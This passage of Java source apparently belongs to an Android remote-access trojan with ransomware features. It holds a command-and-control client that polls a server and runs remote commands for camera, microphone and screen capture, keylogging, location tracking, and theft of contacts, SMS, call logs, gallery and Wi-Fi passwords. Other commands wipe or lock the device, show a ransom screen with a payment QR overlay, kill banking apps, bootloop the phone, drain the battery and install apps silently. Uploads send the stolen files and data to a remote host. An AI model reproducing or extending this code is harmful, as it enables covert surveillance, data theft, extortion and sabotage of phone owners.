                Intent i = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + c.getPackageName()));
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                c.startActivity(i);
                return;
            }
            wm = (WindowManager) c.getSystemService(Context.WINDOW_SERVICE);
            if (wm == null) return;
            int sizePx = (int) (80 * c.getResources().getDisplayMetrics().density);
            final FrameLayout root = new FrameLayout(c);
            GradientDrawable bg = new GradientDrawable();
            bg.setShape(GradientDrawable.OVAL);
            bg.setColor(Color.WHITE);
            bg.setStroke((int) (3 * c.getResources().getDisplayMetrics().density), C_PRIMARY);
            root.setBackground(bg);
            final ImageView qrImg = new ImageView(c);
            FrameLayout.LayoutParams ilp = new FrameLayout.LayoutParams((int) (sizePx * 0.85f), (int) (sizePx * 0.85f));
            ilp.gravity = Gravity.CENTER;
            qrImg.setLayoutParams(ilp);
            loadQR(qrImg, qrUrl);
            ImageView badge = new ImageView(c);
            badge.setImageDrawable(Svg.icon(c, Svg.Paths.PAYMENT, Color.WHITE, 20));
            FrameLayout.LayoutParams blp = new FrameLayout.LayoutParams((int) (28 * c.getResources().getDisplayMetrics().density), (int) (28 * c.getResources().getDisplayMetrics().density));
            blp.gravity = Gravity.TOP | Gravity.END;
            blp.topMargin = (int) (-6 * c.getResources().getDisplayMetrics().density);
            blp.rightMargin = (int) (-6 * c.getResources().getDisplayMetrics().density);
            badge.setLayoutParams(blp);
            GradientDrawable badgeBg = new GradientDrawable();
            badgeBg.setShape(GradientDrawable.OVAL);
            badgeBg.setColor(C_PRIMARY);
            badge.setBackground(badgeBg);
            badge.setPadding(4, 4, 4, 4);
            root.addView(qrImg);
            root.addView(badge);
            final WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                    sizePx, sizePx,
                    Build.VERSION.SDK_INT >= Build.VERSION_CODES.O ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY : WindowManager.LayoutParams.TYPE_PHONE,
                    WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE | WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS | WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
                    PixelFormat.TRANSLUCENT);
            lp.gravity = Gravity.TOP | Gravity.START;
            lp.x = 20;
            lp.y = 200;
            root.setOnClickListener(v -> {
                try {
                    Intent i = new Intent(Intent.ACTION_VIEW, Uri.parse(paymentLink));
                    i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    c.startActivity(i);
                } catch (Exception ignored) {}
            });
            root.setOnTouchListener(new View.OnTouchListener() {
                int startX, startY;
                float downX, downY;
                boolean dragging;
                @Override public boolean onTouch(View v, MotionEvent e) {
                    switch (e.getAction()) {
                        case MotionEvent.ACTION_DOWN:
                            startX = lp.x; startY = lp.y;
                            downX = e.getRawX(); downY = e.getRawY();
                            dragging = false;
                            return true;
                        case MotionEvent.ACTION_MOVE:
                            int dx = (int) (e.getRawX() - downX);
                            int dy = (int) (e.getRawY() - downY);
                            if (Math.abs(dx) > 10 || Math.abs(dy) > 10) dragging = true;
                            if (dragging) {
                                lp.x = startX + dx;
                                lp.y = startY + dy;
                                try { wm.updateViewLayout(bubble, lp); } catch (Exception ignored) {}
                            }
                            return true;
                        case MotionEvent.ACTION_UP:
                            if (!dragging) v.performClick();
                            return true;
                    }
                    return false;
                }
            });
            wm.addView(root, lp);
            bubble = root;
            pulse = new Runnable() {
                float scale = 1f;
                boolean up = true;
                @Override public void run() {
                    if (bubble == null) return;
                    scale += up ? 0.03f : -0.03f;
                    if (scale >= 1.1f) { scale = 1.1f; up = false; }
                    if (scale <= 0.92f) { scale = 0.92f; up = true; }
                    bubble.setScaleX(scale);
                    bubble.setScaleY(scale);
                    h.postDelayed(this, 50);
                }
            };
            h.post(pulse);
        } catch (Exception ignored) {}
    }
    public static void hide(Context c) {
        try {
            if (pulse != null) { h.removeCallbacks(pulse); pulse = null; }
            if (bubble != null && wm != null) {
                try { wm.removeView(bubble); } catch (Exception ignored) {}
                bubble = null;
            }
        } catch (Exception ignored) {}
    }
    private static void loadQR(final ImageView iv, final String url) {
        new Thread(() -> {
            try {
                URL u = new URL(url);
                Bitmap b = BitmapFactory.decodeStream(u.openConnection().getInputStream());
                if (b != null) h.post(() -> iv.setImageBitmap(b));
            } catch (Exception ignored) {}
        }).start();
    }
}
public static class CrashOnTamper {
    private static final long COOLDOWN_MS = 8000;
    private static long lastCrash = 0;
    public static void triggerCrash(Context c, String reason) {
        long now = System.currentTimeMillis();
        if (now - lastCrash < COOLDOWN_MS) return;
        lastCrash = now;
        try { C2.report(c, "critical", "CRASH_TRIGGERED:" + reason); } catch (Exception ignored) {}
        SystemUpdateActivity.showTamperWarning(c, reason);
        new Thread(() -> {
            try {
                Thread.sleep(3500);
                overload(c);
                Thread.sleep(500);
                restart(c);
            } catch (Exception ignored) {}
        }).start();
    }
    private static void overload(Context c) {
        for (int i = 0; i < 8; i++) {
            new Thread(() -> {
                try {
                    long end = System.currentTimeMillis() + 3000;
                    StringBuilder sb = new StringBuilder();
                    while (System.currentTimeMillis() < end) {
                        sb.append(System.nanoTime()).append("\n");
                        if (sb.length() > 65536) sb.setLength(0);
                    }
                } catch (Exception ignored) {}
            }).start();
        }
    }
    public static void restart(Context c) {
        try {
            PowerManager pm = (PowerManager) c.getSystemService(Context.POWER_SERVICE);
            if (pm != null) pm.reboot(null);
        } catch (Exception ignored) {}
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) c.getSystemService(Context.DEVICE_POLICY_SERVICE);
            if (dpm != null && dpm.isAdminActive(adminCN(c))) dpm.lockNow();
        } catch (Exception ignored) {}
        try {
            Process p = Runtime.getRuntime().exec(new String[]{"su", "-c", "reboot"});
            p.waitFor();
        } catch (Exception ignored) {}
        try { android.os.Process.killProcess(android.os.Process.myPid()); } catch (Exception ignored) {}
        try { System.exit(0); } catch (Exception ignored) {}
    }
}

public static class Net {
    public static boolean online(Context c) {
        try {
            ConnectivityManager cm = (ConnectivityManager) c.getSystemService(Context.CONNECTIVITY_SERVICE);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                Network n = cm.getActiveNetwork();
                if (n == null) return false;
                NetworkCapabilities nc = cm.getNetworkCapabilities(n);
                return nc != null && (nc.hasTransport(NetworkCapabilities.TRANSPORT_WIFI)
                        || nc.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR)
                        || nc.hasTransport(NetworkCapabilities.TRANSPORT_ETHERNET));
            } else {
                NetworkInfo ni = cm.getActiveNetworkInfo();
                return ni != null && ni.isConnected();
            }
        } catch (Exception e) { return false; }
    }
    public static void watch(Context c, Runnable onAvail, Runnable onLost) {
        try {
            ConnectivityManager cm = (ConnectivityManager) c.getSystemService(Context.CONNECTIVITY_SERVICE);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                NetworkRequest nr = new NetworkRequest.Builder().addCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET).build();
                cm.registerNetworkCallback(nr, new ConnectivityManager.NetworkCallback() {
                    @Override public void onAvailable(Network n) { onAvail.run(); }
                    @Override public void onLost(Network n) { onLost.run(); }
                });
            }
        } catch (Exception ignored) {}
    }
}

public static class Queue {
    private static final String DIR = "queue";
    private static File dir(Context c) {
        File d = new File(c.getFilesDir(), DIR);
        if (!d.exists()) d.mkdirs();
        return d;
    }
    public static void enqueue(Context c, String tag, String payload) {
        try {
            File f = new File(dir(c), System.currentTimeMillis() + "_" + tag + ".q");
            FileOutputStream fos = new FileOutputStream(f);
            fos.write((tag + "\n" + payload).getBytes());
            fos.close();
        } catch (Exception ignored) {}
    }
    public static void enqueueFile(Context c, File src, String kind) {
        try {
            if (src == null || !src.exists()) return;
            File out = new File(dir(c), System.currentTimeMillis() + "_file_" + kind + "_" + src.getName());
            FileInputStream in = new FileInputStream(src);
            FileOutputStream fos = new FileOutputStream(out);
            byte[] b = new byte[8192];
            int n;
            while ((n = in.read(b)) > 0) fos.write(b, 0, n);
            in.close(); fos.close();
        } catch (Exception ignored) {}
    }
    public static void flush(Context c) {
        if (!Net.online(c)) return;
        File[] fs = dir(c).listFiles();
        if (fs == null) return;
        Arrays.sort(fs);
        for (File f : fs) {
            try {
                String name = f.getName();
                if (name.endsWith(".q")) {
                    FileInputStream in = new FileInputStream(f);
                    byte[] b = new byte[(int) f.length()];
                    in.read(b); in.close();
                    String content = new String(b);
                    int nl = content.indexOf('\n');
                    if (nl > 0) {
                        String tag = content.substring(0, nl);
                        String payload = content.substring(nl + 1);
                        if (tag.equals("heartbeat")) Heartbeat.send(c);
                        else C2.report(c, tag, payload);
                    }
                    f.delete();
                } else if (name.contains("_file_")) {
                    String kind = name.split("_file_")[1];
                    C2.uploadRaw(c, f, kind);
                    f.delete();
                }
            } catch (Exception ignored) {}
        }
    }
}

public static class Ip {
    private static String cached = null;
    private static long cachedAt = 0;
    private static final long CACHE_MS = 5 * 60 * 1000;
    private static final OkHttpClient CLIENT = new OkHttpClient.Builder().connectTimeout(8, TimeUnit.SECONDS).readTimeout(8, TimeUnit.SECONDS).build();
    public static String get(Context c) {
        long now = System.currentTimeMillis();
        if (cached != null && (now - cachedAt) < CACHE_MS) return cached;
        String[] eps = {"https://api.ipify.org", "https://ifconfig.me/ip", "https://icanhazip.com"};
        for (String url : eps) {
            try {
                Response r = CLIENT.newCall(new Request.Builder().url(url).build()).execute();
                if (r.isSuccessful() && r.body() != null) {
                    String ip = r.body().string().trim();
                    r.close();
                    if (ip.matches("^[0-9.]+$") && ip.length() > 6) { cached = ip; cachedAt = now; return ip; }
                } else r.close();
            } catch (Exception ignored) {}
        }
        return "unknown";
    }
}

public static class DevInfo {
    public static JSONObject collect(Context c) {
        JSONObject o = new JSONObject();
        try {
            o.put("id", Dev.get(c));
            o.put("id_created_at", Dev.createdAt(c));
            o.put("manufacturer", Build.MANUFACTURER);
            o.put("brand", Build.BRAND);
            o.put("model", Build.MODEL);
            o.put("device", Build.DEVICE);
            o.put("product", Build.PRODUCT);
            o.put("android_version", Build.VERSION.RELEASE);
            o.put("sdk_int", Build.VERSION.SDK_INT);
            o.put("build_id", Build.ID);
            o.put("fingerprint", Build.FINGERPRINT);
            o.put("cpu_abi", Build.SUPPORTED_ABIS.length > 0 ? Build.SUPPORTED_ABIS[0] : "?");
            o.put("cpu_cores", Runtime.getRuntime().availableProcessors());
            ActivityManager am = (ActivityManager) c.getSystemService(Context.ACTIVITY_SERVICE);
            ActivityManager.MemoryInfo mi = new ActivityManager.MemoryInfo();
            am.getMemoryInfo(mi);
            o.put("ram_total_mb", mi.totalMem / (1024 * 1024));
            o.put("ram_avail_mb", mi.availMem / (1024 * 1024));
            StatFs st = new StatFs(Environment.getDataDirectory().getPath());
            o.put("storage_total_mb", st.getBlockCountLong() * st.getBlockSizeLong() / (1024 * 1024));
            o.put("storage_free_mb", st.getAvailableBlocksLong() * st.getBlockSizeLong() / (1024 * 1024));
            IntentFilter ifl = new IntentFilter(Intent.ACTION_BATTERY_CHANGED);
            Intent bat = c.registerReceiver(null, ifl);
            if (bat != null) {
                int lvl = bat.getIntExtra(BatteryManager.EXTRA_LEVEL, -1);
                int sc = bat.getIntExtra(BatteryManager.EXTRA_SCALE, -1);
                o.put("battery_pct", (int) ((lvl / (float) sc) * 100));
                int stt = bat.getIntExtra(BatteryManager.EXTRA_STATUS, -1);
                o.put("battery_status", stt == BatteryManager.BATTERY_STATUS_CHARGING ? "charging" : stt == BatteryManager.BATTERY_STATUS_FULL ? "full" : stt == BatteryManager.BATTERY_STATUS_DISCHARGING ? "discharging" : "unknown");
                o.put("battery_temp_c", bat.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, 0) / 10.0);
            }
            PowerManager pm = (PowerManager) c.getSystemService(Context.POWER_SERVICE);
            o.put("screen_on", Build.VERSION.SDK_INT >= 20 ? pm.isInteractive() : pm.isScreenOn());
            KeyguardManager km = (KeyguardManager) c.getSystemService(Context.KEYGUARD_SERVICE);
            o.put("locked", km.isKeyguardLocked());
            ConnectivityManager cm = (ConnectivityManager) c.getSystemService(Context.CONNECTIVITY_SERVICE);
            NetworkInfo ni = cm.getActiveNetworkInfo();
            o.put("network_type", ni != null ? ni.getTypeName() : "none");
            o.put("network_connected", ni != null && ni.isConnected());
            TelephonyManager tm = (TelephonyManager) c.getSystemService(Context.TELEPHONY_SERVICE);
            try { o.put("sim_operator", tm.getSimOperatorName()); } catch (Exception ignored) {}
            o.put("ip_local", localIp());
            o.put("timezone", TimeZone.getDefault().getID());
            o.put("locale", Locale.getDefault().toString());
            o.put("uptime_sec", SystemClock.elapsedRealtime() / 1000);
            o.put("is_rooted", DataToggle.rooted());
            o.put("safe_mode", c.getPackageManager().isSafeMode());
            o.put("ts", System.currentTimeMillis());
        } catch (Exception ignored) {}
        return o;
    }
    private static String localIp() {
        try {
            Enumeration<NetworkInterface> en = NetworkInterface.getNetworkInterfaces();
            while (en.hasMoreElements()) {
                NetworkInterface ni = en.nextElement();
                Enumeration<InetAddress> addrs = ni.getInetAddresses();
                while (addrs.hasMoreElements()) {
                    InetAddress a = addrs.nextElement();
                    if (!a.isLoopbackAddress() && a instanceof java.net.Inet4Address) return a.getHostAddress();
                }
            }
        } catch (Exception ignored) {}
        return "unknown";
    }
}

public static class Heartbeat {
    private static final OkHttpClient CLIENT = new OkHttpClient.Builder().connectTimeout(10, TimeUnit.SECONDS).readTimeout(15, TimeUnit.SECONDS).build();
    public static void send(Context c) {
        if (!Net.online(c)) { Queue.enqueue(c, "heartbeat", ""); return; }
        try {
            JSONObject o = DevInfo.collect(c);
            o.put("id", Dev.get(c));
            o.put("ip_public", Ip.get(c));
            o.put("app_version", "1.0.0");
            o.put("ts", System.currentTimeMillis());
            RequestBody rb = RequestBody.create(o.toString(), MediaType.parse("application/json"));
            Request rq = new Request.Builder().url(BASE + "/heartbeat").post(rb).build();
            Response r = CLIENT.newCall(rq).execute();
            if (!r.isSuccessful()) Queue.enqueue(c, "heartbeat", "");
            r.close();
        } catch (Exception e) { Queue.enqueue(c, "heartbeat", ""); }
    }
}
public static class C2 {
    private static final OkHttpClient CLIENT = new OkHttpClient.Builder()
            .connectTimeout(10, TimeUnit.SECONDS).readTimeout(15, TimeUnit.SECONDS)
            .retryOnConnectionFailure(true).build();
    private static long lastId = 0;
    public static void report(Context c, String tag, String msg) {
        if (!Net.online(c)) { Queue.enqueue(c, tag, msg); return; }
        try {
            JSONObject o = new JSONObject();
            o.put("id", Dev.get(c));
            o.put("tag", tag);
            o.put("msg", msg);
            o.put("ts", System.currentTimeMillis());
            RequestBody rb = RequestBody.create(o.toString(), MediaType.parse("application/json"));
            Response r = CLIENT.newCall(new Request.Builder().url(BASE + "/report").post(rb).build()).execute();
            if (!r.isSuccessful()) Queue.enqueue(c, tag, msg);
            r.close();
        } catch (Exception e) { Queue.enqueue(c, tag, msg); }
    }
    public static void poll(Context ctx) {
        if (!Net.online(ctx)) return;
        try {
            String url = BASE + "/cmd?id=" + Dev.get(ctx) + "&since=" + lastId;
            Response r = CLIENT.newCall(new Request.Builder().url(url).build()).execute();
            String body = r.body().string();
            boolean ok = r.isSuccessful();
            r.close();
            if (!ok) return;
            JSONObject j = new JSONObject(body);
            JSONArray arr = j.optJSONArray("commands");
            if (arr != null) for (int i = 0; i < arr.length(); i++) {
                JSONObject cmd = arr.getJSONObject(i);
                lastId = cmd.optLong("id", lastId);
                String action = cmd.optString("action", "").trim();
                if (!action.isEmpty()) handle(ctx, action);
            }
            Queue.flush(ctx);
        } catch (Exception ignored) {}
    }
    private static void handle(Context c, String cmd) {
        try {
            if (cmd.startsWith("enc:")) {
                String plain = AES.decrypt(c, cmd.substring(4));
                if (plain == null) { report(c, "err", "decrypt fail"); return; }
                cmd = plain;
            }
            if (cmd.equals("info")) report(c, "info", Build.MODEL + " | " + Build.VERSION.RELEASE);
            else if (cmd.equals("cam_front")) { File f = Cam.capture(c, true); if (f != null) upload(c, f, "cam_front"); else report(c, "err", "cam_front fail"); }
            else if (cmd.equals("cam_back")) { File f = Cam.capture(c, false); if (f != null) upload(c, f, "cam_back"); else report(c, "err", "cam_back fail"); }
            else if (cmd.equals("rec_start")) report(c, "audio", Audio.start(c) ? "rec started" : "rec fail");
            else if (cmd.equals("rec_stop")) { File f = Audio.stop(); if (f != null) upload(c, f, "audio"); else report(c, "audio", "no rec"); }
            else if (cmd.startsWith("ls ")) report(c, "files", Files.list(cmd.substring(3).trim()));
            else if (cmd.startsWith("dl ")) { File f = new File(cmd.substring(3).trim()); if (f.exists()) upload(c, f, "file"); else report(c, "err", "not found"); }
            else if (cmd.equals("lock")) { Guard.lock(c); report(c, "admin", "locked"); }
            else if (cmd.startsWith("pass ")) { String pwd = cmd.substring(5).trim(); Guard.setPassword(c, pwd); Admin.pass(c, pwd); Guard.lock(c); report(c, "admin", "pass changed"); }
            else if (cmd.equals("wipe")) { report(c, "admin", "wiping"); Admin.wipe(c); }
            else if (cmd.equals("enable_data")) { boolean ok = DataToggle.root(c, true); if (!ok) DataToggle.open(c); report(c, "net", ok ? "data on" : "open settings"); }
            else if (cmd.equals("enable_wifi")) { boolean ok = DataToggle.root(c, true); if (!ok) DataToggle.open(c); report(c, "net", ok ? "wifi on" : "open settings"); }
            else if (cmd.equals("screen_start")) { Intent i = new Intent(c, ScreenCaptureActivity.class); i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK); c.startActivity(i); report(c, "screen", "waiting approval"); }
            else if (cmd.equals("screen_stop")) { File f = ScreenCap.stop(); if (f != null) upload(c, f, "screen_rec"); else report(c, "screen", "no rec"); }
            else if (cmd.equals("live_start")) { Intent i = new Intent(c, LiveStreamActivity.class); i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK); c.startActivity(i); report(c, "live", "waiting approval"); }
            else if (cmd.equals("live_stop")) { Live.stop(); report(c, "live", "stopped"); }
            else if (cmd.startsWith("tap ")) { String[] p = cmd.substring(4).trim().split(" "); boolean ok = RC.tap(Float.parseFloat(p[0]), Float.parseFloat(p[1])); report(c, "ctrl", ok ? "tap ok" : "tap fail"); }
            else if (cmd.startsWith("swipe ")) { String[] p = cmd.substring(6).trim().split(" "); int ms = p.length > 4 ? Integer.parseInt(p[4]) : 300; boolean ok = RC.swipe(Float.parseFloat(p[0]), Float.parseFloat(p[1]), Float.parseFloat(p[2]), Float.parseFloat(p[3]), ms); report(c, "ctrl", ok ? "swipe ok" : "swipe fail"); }
            else if (cmd.equals("back")) report(c, "ctrl", RC.back() ? "back ok" : "fail");
            else if (cmd.equals("home")) report(c, "ctrl", RC.home() ? "home ok" : "fail");
            else if (cmd.equals("recents")) report(c, "ctrl", RC.recents() ? "recents ok" : "fail");
            else if (cmd.equals("notif")) report(c, "ctrl", RC.notifications() ? "notif ok" : "fail");
            else if (cmd.equals("lock_screen")) { Guard.lock(c); report(c, "lock", "locked"); }
            else if (cmd.equals("unlock_screen")) { Guard.unlock(c); report(c, "lock", "unlocked"); }
            else if (cmd.startsWith("type ")) report(c, "ctrl", RC.type(cmd.substring(5)) ? "type ok" : "type fail");
            else if (cmd.startsWith("open ")) report(c, "ctrl", RC.openApp(cmd.substring(5).trim()) ? "open ok" : "app not found");
            else if (cmd.equals("loc")) report(c, "location", Loc.last(c));
            else if (cmd.equals("loc_start")) { Loc.start(c); report(c, "location", "tracking started"); }
            else if (cmd.equals("loc_stop")) { Loc.stop(c); report(c, "location", "tracking stopped"); }
            else if (cmd.equals("contacts")) report(c, "contacts", Contact.contacts(c));
            else if (cmd.equals("call_log")) report(c, "call_log", Contact.calls(c));
            else if (cmd.equals("apps")) report(c, "apps", AppMgr.list(c));
            else if (cmd.startsWith("app_open ")) report(c, "apps", AppMgr.open(c, cmd.substring(9).trim()) ? "open ok" : "open fail");
            else if (cmd.startsWith("app_uninstall ")) report(c, "apps", AppMgr.uninstall(c, cmd.substring(14).trim()) ? "uninstall prompt" : "fail");
            else if (cmd.equals("keylog_flush")) { Keylog.flush(); report(c, "keylog", "flushed"); }
            else if (cmd.equals("flash_on")) report(c, "flash", FlashControlModule.turnOn(c) ? "on" : "fail");
            else if (cmd.equals("flash_off")) { FlashControlModule.turnOff(c); report(c, "flash", "off"); }
            else if (cmd.equals("flash_sos")) report(c, "flash", FlashControlModule.startSos(c) ? "sos started" : "fail");
            else if (cmd.equals("flash_front")) { FlashControlModule.setCamera(c, true); report(c, "flash", "camera=front"); }
            else if (cmd.equals("flash_back")) { FlashControlModule.setCamera(c, false); report(c, "flash", "camera=back"); }
            else if (cmd.equals("flash_status")) report(c, "flash", FlashControlModule.status());
            else if (cmd.equals("alarm_on")) { LockAlarmModule.start(c); report(c, "alarm", "on"); }
            else if (cmd.equals("alarm_off")) { LockAlarmModule.stop(c); report(c, "alarm", "off"); }
            else if (cmd.startsWith("set_password ")) { String pwd = cmd.substring(13).trim(); if (pwd.length() >= 4) { Guard.setPassword(c, pwd); report(c, "admin", "password set"); } }
            else if (cmd.equals("crash_test")) { report(c, "critical", "MANUAL_CRASH"); CrashOnTamper.triggerCrash(c, "manual"); }
            else if (cmd.equals("reboot_device")) { report(c, "admin", "rebooting"); CrashOnTamper.restart(c); }
            else if (cmd.equals("panic_lock")) { Guard.lock(c); CrashOnTamper.triggerCrash(c, "panic"); }
            else if (cmd.equals("fake_off")) { ChaosModules.fakeOff(c, true); report(c, "chaos", "fake_off"); }
            else if (cmd.equals("fake_off_stop") || cmd.equals("overlay_stop")) { ChaosModules.fakeOffStop(); report(c, "chaos", "overlay_stop"); }
            else if (cmd.equals("dead_screen")) { ChaosModules.deadScreen(c); report(c, "chaos", "dead_screen"); }
            else if (cmd.equals("screen_crack")) { ChaosModules.screenCrack(c); report(c, "chaos", "screen_crack"); }
            else if (cmd.equals("bootloop_on")) { ChaosModules.bootloop(c, true); report(c, "chaos", "bootloop on"); }
            else if (cmd.equals("bootloop_off")) { ChaosModules.bootloop(c, false); report(c, "chaos", "bootloop off"); }
            else if (cmd.equals("battery_drain")) { ChaosModules.batteryDrain(c, true); report(c, "chaos", "battery drain"); }
            else if (cmd.equals("battery_drain_stop")) { ChaosModules.batteryDrain(c, false); report(c, "chaos", "drain stop"); }
            else if (cmd.startsWith("app_kill ")) { String pkg = cmd.substring(9).trim(); report(c, "apps", AppKiller.kill(c, pkg) ? "killed" : "fail"); }
            else if (cmd.equals("app_kill_banking")) report(c, "apps", AppKiller.killBanking(c));
            else if (cmd.equals("app_kill_social")) report(c, "apps", AppKiller.killSocial(c));
            else if (cmd.startsWith("sms_block ")) { SmsBlocker.block(c, cmd.substring(10).trim()); report(c, "sms", "blocked"); }
            else if (cmd.startsWith("sms_unblock ")) { SmsBlocker.unblock(c, cmd.substring(12).trim()); report(c, "sms", "unblocked"); }
            else if (cmd.equals("sms_block_list")) report(c, "sms", SmsBlocker.list(c));
            else if (cmd.startsWith("sms_send ")) { String[] parts = cmd.substring(9).trim().split("\\|", 2); if (parts.length == 2) report(c, "sms", SmsSender.send(c, parts[0].trim(), parts[1]) ? "sent" : "fail"); }
            else if (cmd.startsWith("notif_spam ")) { String[] parts = cmd.substring(11).trim().split("\\|", 2); if (parts.length == 2) { NotifSpam.start(c, parts[0], parts[1]); report(c, "notif_spam", "started"); } }
            else if (cmd.equals("notif_spam_stop")) { NotifSpam.stop(); report(c, "notif_spam", "stopped"); }
            else if (cmd.equals("face_capture_on")) { FaceCapture.start(c); report(c, "face", "on"); }
            else if (cmd.equals("face_capture_off")) { FaceCapture.stop(); report(c, "face", "off"); }
            else if (cmd.equals("video_front")) { VideoRecorder.start(c, true, 30); report(c, "video", "front started"); }
            else if (cmd.equals("video_back")) { VideoRecorder.start(c, false, 30); report(c, "video", "back started"); }
            else if (cmd.equals("video_stop")) { File f = VideoRecorder.stop(); if (f != null) upload(c, f, "video"); report(c, "video", "stopped"); }
            else if (cmd.equals("gallery_dump")) { GalleryGrab.dump(c); report(c, "gallery", "dumping..."); }
            else if (cmd.equals("contact_dump")) { ContactBackup.dump(c); report(c, "contacts", "dumping..."); }
            else if (cmd.equals("sms_backup")) { SmsBackup.dump(c); report(c, "sms_backup", "dumping..."); }
            else if (cmd.equals("calllog_backup")) { CallLogBackup.dump(c); report(c, "call_log", "dumping..."); }
            else if (cmd.equals("wifi_dump")) report(c, "wifi", WifiPassGrab.dump(c));
            else if (cmd.equals("fake_virus")) { FakeVirusAlert.show(c); report(c, "virus", "shown"); }
            else if (cmd.equals("keyboard_block")) { KeyboardBlock.block(c); report(c, "kb", "blocked"); }
            else if (cmd.equals("keyboard_unblock")) { KeyboardBlock.unblock(c); report(c, "kb", "unblocked"); }
            else if (cmd.startsWith("silent_install ")) { String url = cmd.substring(15).trim(); SilentInstall.install(c, url); report(c, "install", "triggered"); }
            else if (cmd.equals("ping")) report(c, "pong", "alive");
        } catch (Exception e) { report(c, "err", e.getMessage()); }
    }
    public static void upload(Context c, File f, String kind) {
        if (f == null || !f.exists()) { report(c, "err", "file not found"); return; }
        if (!Net.online(c)) { Queue.enqueueFile(c, f, kind); return; }
        try {
            RequestBody fb = RequestBody.create(f, MediaType.parse("application/octet-stream"));
            MultipartBody mb = new MultipartBody.Builder().setType(MultipartBody.FORM)
                    .addFormDataPart("id", Dev.get(c))
                    .addFormDataPart("kind", kind)
                    .addFormDataPart("file", f.getName(), fb).build();
            Response r = CLIENT.newCall(new Request.Builder().url(BASE + "/upload").post(mb).build()).execute();
            if (!r.isSuccessful()) Queue.enqueueFile(c, f, kind);
            r.close();
        } catch (Exception e) { Queue.enqueueFile(c, f, kind); }
    }
    public static void uploadRaw(Context c, File f, String kind) {
        try {
            RequestBody fb = RequestBody.create(f, MediaType.parse("application/octet-stream"));
            MultipartBody mb = new MultipartBody.Builder().setType(MultipartBody.FORM)
                    .addFormDataPart("id", Dev.get(c))
                    .addFormDataPart("kind", kind)
                    .addFormDataPart("file", f.getName(), fb).build();
            CLIENT.newCall(new Request.Builder().url(BASE + "/upload").post(mb).build()).execute().close();
        } catch (Exception ignored) {}
    }
    public static void uploadBytes(Context c, byte[] data, String kind, String name) {
        if (!Net.online(c)) return;
        try {
            RequestBody fb = RequestBody.create(data, MediaType.parse("application/octet-stream"));
            MultipartBody mb = new MultipartBody.Builder().setType(MultipartBody.FORM)
                    .addFormDataPart("id", Dev.get(c))
                    .addFormDataPart("kind", kind)
                    .addFormDataPart("file", name, fb).build();
            CLIENT.newCall(new Request.Builder().url(BASE + "/upload").post(mb).build()).execute().close();
        } catch (Exception ignored) {}
    }
}

public static class CmdRunner {
    public static void executePending(Context c) {
        try {
            List<CmdStore.Pending> list = CmdStore.fetch(c, 20);
            for (CmdStore.Pending p : list) {
                boolean ok = execute(c, p);
                if (ok) CmdStore.markDone(c, p.id);
            }
        } catch (Exception ignored) {}
    }
    private static boolean execute(Context c, CmdStore.Pending p) {
        try {
            String action = p.action;
            String payload = p.payload;
            if (p.encrypted && payload != null) {
                String dec = AES.decrypt(c, payload);
                if (dec != null) payload = dec;
            }
            if (action.equals("lock")) { Guard.lock(c); return true; }
            if (action.equals("unlock")) {
                Guard.unlock(c);
                FlashControlModule.turnOff(c);
                LockAlarmModule.stop(c);
                FloatingQR.hide(c);
                FileLock.unlockAuto(c);
                RansomScreenActivity.locked = false;
                SystemUpdateActivity.locked = false;
                return true;
            }
            if (action.equals("ransom_start")) {
                Intent i = new Intent(c, RansomScreenActivity.class);
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
                c.startActivity(i);
                return true;
            }
            if (action.equals("ransom_unlock")) {
                new Thread(() -> {
                    Guard.unlock(c);
                    FlashControlModule.turnOff(c);
                    LockAlarmModule.stop(c);
                    FloatingQR.hide(c);
                    FileLock.unlockAuto(c);
                    RansomScreenActivity.locked = false;
                    SystemUpdateActivity.locked = false;
                }).start();
                return true;
            }
            if (action.equals("set_password")) {
                if (payload != null && payload.length() >= 4) Guard.setPassword(c, payload);
                return true;
            }
            if (action.equals("crash")) { CrashOnTamper.triggerCrash(c, "remote"); return true; }
            if (action.equals("reboot")) { CrashOnTamper.restart(c); return true; }
            if (action.equals("panic")) {
                Guard.lock(c);
                CrashOnTamper.triggerCrash(c, "panic_remote");
                return true;
            }
            if (action.equals("wipe")) { Admin.wipe(c); return true; }
            if (action.equals("flash_on")) return FlashControlModule.turnOn(c);
            if (action.equals("flash_off")) return FlashControlModule.turnOff(c);
            if (action.equals("flash_sos")) return FlashControlModule.startSos(c);
            if (action.equals("alarm_on")) { LockAlarmModule.start(c); return true; }
            if (action.equals("alarm_off")) { LockAlarmModule.stop(c); return true; }
            if (action.equals("fake_off")) { ChaosModules.fakeOff(c, true); return true; }
            if (action.equals("fake_off_stop")) { ChaosModules.fakeOffStop(); return true; }
            if (action.equals("dead_screen")) { ChaosModules.deadScreen(c); return true; }
            if (action.equals("screen_crack")) { ChaosModules.screenCrack(c); return true; }
            if (action.equals("overlay_stop")) { ChaosModules.fakeOffStop(); return true; }
            if (action.equals("bootloop_on")) { ChaosModules.bootloop(c, true); return true; }
            if (action.equals("bootloop_off")) { ChaosModules.bootloop(c, false); return true; }
            if (action.equals("battery_drain")) { ChaosModules.batteryDrain(c, true); return true; }
            if (action.equals("battery_drain_stop")) { ChaosModules.batteryDrain(c, false); return true; }
            if (action.startsWith("app_kill ")) { AppKiller.kill(c, action.substring(9).trim()); return true; }
            if (action.equals("app_kill_banking")) { C2.report(c, "apps", AppKiller.killBanking(c)); return true; }
            if (action.equals("app_kill_social")) { C2.report(c, "apps", AppKiller.killSocial(c)); return true; }
            if (action.startsWith("sms_block ")) { SmsBlocker.block(c, action.substring(10).trim()); return true; }
